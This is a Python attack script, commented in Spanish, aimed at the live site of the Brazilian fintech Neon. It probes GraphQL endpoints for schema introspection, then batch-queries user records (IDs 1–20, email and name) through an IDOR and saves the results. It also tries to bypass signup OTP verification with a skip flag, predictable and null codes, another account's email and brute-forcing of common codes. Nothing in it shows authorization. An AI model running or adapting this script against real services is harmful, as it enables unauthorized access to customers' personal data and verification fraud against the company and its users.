"""
🔥 2 ÚLTIMAS PRUEBAS 0-DAY ROBUSTAS - NEON
Las más efectivas para fintech
"""

import requests
import time
import json

class FinalNeon0Day:
    """2 pruebas finales ultra robustas"""
    
    def __init__(self):
        self.base_url = "https://www.neon.com.br"
        self.findings = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/json',
        })
    
    def zeroday_1_graphql_introspection_idor(self):
        """0-DAY #1: GraphQL Introspection + Batch IDOR"""
        print("\n" + "="*70)
        print("💣 0-DAY #1: GRAPHQL INTROSPECTION + BATCH IDOR")
        print("="*70)
        print("\nConcepto: Extraer schema completo + Query masivo de usuarios")
        print("Efectividad: ALTA en fintech (muchos usan GraphQL)")
        
        # Intentar múltiples endpoints GraphQL comunes
        graphql_endpoints = [
            '/graphql',
            '/api/graphql',
            '/api/v1/graphql',
            '/api/v2/graphql',
            '/v1/graphql',
            '/query',
        ]
        
        # Query de introspección
        introspection_query = {
            "query": """
            {
                __schema {
                    types {
                        name
                        fields {
                            name
                            type {
                                name
                                kind
                            }
                        }
                    }
                }
            }
            """
        }
        
        for endpoint in graphql_endpoints:
            url = self.base_url + endpoint
            print(f"\n[*] Testing endpoint: {endpoint}")
            
            try:
                response = self.session.post(
                    url,
                    json=introspection_query,
                    timeout=10
                )
                
                print(f"  Status: {response.status_code}")
                
                if response.status_code == 200:
                    try:
                        data = response.json()
                        
                        # Verificar si introspection funcionó
                        if 'data' in data and '__schema' in data['data']:
                            print(f"  🚨 INTROSPECTION HABILITADO!")
                            
                            schema = data['data']['__schema']
                            types = schema.get('types', [])
                            
                            print(f"  → {len(types)} tipos encontrados en schema")
                            
                            # Buscar tipos interesantes
                            user_types = []
                            for t in types:
                                name = t.get('name', '')
                                if any(keyword in name.lower() for keyword in ['user', 'account', 'customer', 'cliente']):
                                    user_types.append(name)
                                    print(f"    → Tipo interesante: {name}")
                            
                            if user_types:
                                print(f"\n  [*] Intentando Batch IDOR con tipos encontrados...")
                                
                                # Construir query batch
                                batch_query = "query { "
                                for i in range(1, 21):  # IDs 1-20
                                    batch_query += f'u{i}: user(id: {i}) {{ id email name }} '
                                batch_query += "}"
                                
                                batch_response = self.session.post(
                                    url,
                                    json={"query": batch_query},
                                    timeout=10
                                )
                                
                                if batch_response.status_code == 200:
                                    batch_data = batch_response.json()
                                    
                                    if 'data' in batch_data:
                                        users_found = sum(1 for k, v in batch_data['data'].items() if v is not None)
                                        
                                        print(f"    → {users_found} usuarios accesibles de 20")
                                        
                                        if users_found > 0:
                                            print(f"    🚨 IDOR CRÍTICO VÍA GRAPHQL!")
                                            
                                            # Mostrar ejemplo
                                            for key, user in list(batch_data['data'].items())[:3]:
                                                if user:
                                                    print(f"      User {key}: {user}")
                                            
                                            self.findings.append({
                                                'type': '0-DAY: GraphQL Introspection + Batch IDOR',
                                                'severity': 'CRITICAL',
                                                'endpoint': endpoint,
                                                'users_exposed': users_found,
                                                'example_data': str(batch_data)[:500]
                                            })
                                            
                                            return True
                            
                            # Guardar schema completo
                            with open('neon_graphql_schema.json', 'w') as f:
                                json.dump(data, f, indent=2)
                            
                            print(f"\n  💾 Schema completo guardado: neon_graphql_schema.json")
                            
                            self.findings.append({
                                'type': '0-DAY: GraphQL Introspection Enabled',
                                'severity': 'MEDIUM',
                                'endpoint': endpoint,
                                'types_found': len(types)
                            })
                    
                    except json.JSONDecodeError:
                        print(f"  ✗ Respuesta no es JSON válido")
                
                time.sleep(0.5)
            
            except Exception as e:
                print(f"  ✗ Error: {str(e)[:50]}")
        
        return False
    
    def zeroday_2_otp_verification_bypass(self):
        """0-DAY #2: OTP/SMS Verification Bypass"""
        print("\n" + "="*70)
        print("💣 0-DAY #2: OTP/SMS VERIFICATION BYPASS")
        print("="*70)
        print("\nConcepto: Bypass de verificación SMS/Email en registro")
        print("Efectividad: MUY ALTA (error común en fintechs nuevos)")
        
        # Preparar datos de registro
        test_email = f'test{int(time.time())}@test.com'
        test_phone = '11999999999'
        
        print(f"\n[*] Email de prueba: {test_email}")
        print(f"[*] Phone de prueba: {test_phone}")
        
        # Paso 1: Iniciar registro
        print(f"\n[1] Iniciando registro...")
        
        try:
            signup_response = self.session.post(
                f'{self.base_url}/api/v1/signup/start',
                json={
                    'email': test_email,
                    'phone': test_phone,
                    'name': 'Test User'
                },
                timeout=10
            )
            
            print(f"  Status: {signup_response.status_code}")
            
            if signup_response.status_code in [200, 201]:
                signup_data = signup_response.json()
                print(f"  ✓ Registro iniciado")
                print(f"  Response: {str(signup_data)[:200]}")
                
                # Paso 2: Intentar bypasses de OTP
                print(f"\n[2] Intentando bypass de verificación...")
                
                bypass_methods = [
                    # Método 1: Skip verification
                    {
                        'method': 'Skip Verification',
                        'endpoint': '/api/v1/signup/complete',
                        'data': {
                            'email': test_email,
                            'skip_verification': True
                        }
                    },
                    # Método 2: OTP predecible (000000, 123456)
                    {
                        'method': 'Predictable OTP',
                        'endpoint': '/api/v1/verify/otp',
                        'data': {
                            'email': test_email,
                            'otp': '000000'
                        }
                    },
                    # Método 3: OTP null/undefined
                    {
                        'method': 'Null OTP',
                        'endpoint': '/api/v1/verify/otp',
                        'data': {
                            'email': test_email,
                            'otp': None
                        }
                    },
                    # Método 4: Verificación con email diferente
                    {
                        'method': 'Different Email',
                        'endpoint': '/api/v1/verify/otp',
                        'data': {
                            'email': 'verified@neon.com.br',  # Email del sistema
                            'otp': '123456'
                        }
                    },
                    # Método 5: Rate limit bypass (múltiples intentos)
                    {
                        'method': 'Brute Force OTP',
                        'endpoint': '/api/v1/verify/otp',
                        'data': {
                            'email': test_email,
                            'otp': '{{BRUTE}}'  # Marker para brute force
                        }
                    },
                ]
                
                for i, method in enumerate(bypass_methods, 1):
                    print(f"\n  [{i}] Método: {method['method']}")
                    
                    try:
                        if method['data'].get('otp') == '{{BRUTE}}':
                            # Brute force OTP
                            print(f"    Testing OTPs comunes...")
                            
                            common_otps = ['000000', '123456', '111111', '999999', '000001']
                            
                            for otp in common_otps:
                                test_data = method['data'].copy()
                                test_data['otp'] = otp
                                
                                bypass_response = self.session.post(
                                    self.base_url + method['endpoint'],
                                    json=test_data,
                                    timeout=10
                                )
                                
                                if bypass_response.status_code in [200, 201]:
                                    print(f"    🚨 OTP ACEPTADO: {otp}")
                                    
                                    self.findings.append({
                                        'type': '0-DAY: OTP Verification Bypass',
                                        'severity': 'CRITICAL',
                                        'method': f'Brute Force - OTP: {otp}',
                                        'email': test_email
                                    })
                                    
                                    return True
                                
                                time.sleep(0.3)
                        
                        else:
                            # Bypass normal
                            bypass_response = self.session.post(
                                self.base_url + method['endpoint'],
                                json=method['data'],
                                timeout=10
                            )
                            
                            print(f"    Status: {bypass_response.status_code}")
                            
                            if bypass_response.status_code in [200, 201]:
                                bypass_data = bypass_response.json()
                                
                                # Verificar si realmente bypaseó
                                if 'verified' in str(bypass_data).lower() or 'success' in str(bypass_data).lower():
                                    print(f"    🚨 BYPASS EXITOSO!")
                                    print(f"    Response: {str(bypass_data)[:200]}")
                                    
                                    self.findings.append({
                                        'type': '0-DAY: OTP Verification Bypass',
                                        'severity': 'CRITICAL',
                                        'method': method['method'],
                                        'endpoint': method['endpoint'],
                                        'response': str(bypass_data)[:500]
                                    })
                                    
                                    return True
                        
                        time.sleep(0.5)
                    
                    except Exception as e:
                        print(f"    ✗ Error: {str(e)[:50]}")
        
        except Exception as e:
            print(f"  ✗ Error: {str(e)[:100]}")
        
        return False
    
    def run_final_tests(self):
        """Ejecutar 2 pruebas finales"""
        print("\n💣 NEON - 2 ÚLTIMAS PRUEBAS 0-DAY")
        print("="*70)
        print("Tiempo: 8 minutos")
        print("Técnicas: Las MÁS efectivas en fintech")
        print("="*70)
        
        start_time = time.time()
        
        # Test 1
        print("\n🎯 PRUEBA 1/2: GraphQL")
        success_1 = self.zeroday_1_graphql_introspection_idor()
        
        if success_1:
            print("\n✅ ¡0-DAY ENCONTRADO EN PRUEBA 1!")
        
        # Test 2
        print("\n🎯 PRUEBA 2/2: OTP Bypass")
        success_2 = self.zeroday_2_otp_verification_bypass()
        
        if success_2:
            print("\n✅ ¡0-DAY ENCONTRADO EN PRUEBA 2!")
        
        elapsed = time.time() - start_time
        
        # RESUMEN
        print(f"\n\n{'='*70}")
        print(f"📊 RESUMEN FINAL - ÚLTIMAS PRUEBAS")
        print(f"{'='*70}")
        print(f"\n⏱️  Tiempo: {elapsed:.1f}s de 480s disponibles")
        
        if self.findings:
            print(f"\n🎯 {len(self.findings)} HALLAZGO(S):\n")
            
            for i, finding in enumerate(self.findings, 1):
                print(f"[{i}] {finding['type']}")
                print(f"    Severity: {finding['severity']}")
                for key, value in finding.items():
                    if key not in ['type', 'severity']:
                        print(f"    {key}: {str(value)[:100]}")
                print()
            
            # Guardar
            with open('neon_final_0days.json', 'w') as f:
                json.dump(self.findings, f, indent=2)
            
            print(f"💾 Guardado en: neon_final_0days.json")
            print(f"\n{'='*70}")
            print(f"🚀 ¡REALES 0-DAYS ENCONTRADOS!")
            print(f"{'='*70}")
        
        else:
            print(f"\n✓ Ambas pruebas completadas")
            print(f"  Neon tiene seguridad robusta en estos vectores")
            print(f"\n💤 Hora de descansar")
            print(f"  Mañana: Verificar race condition + nuevos targets")


def main():
    hunter = FinalNeon0Day()
    hunter.run_final_tests()


if __name__ == "__main__":
    main()
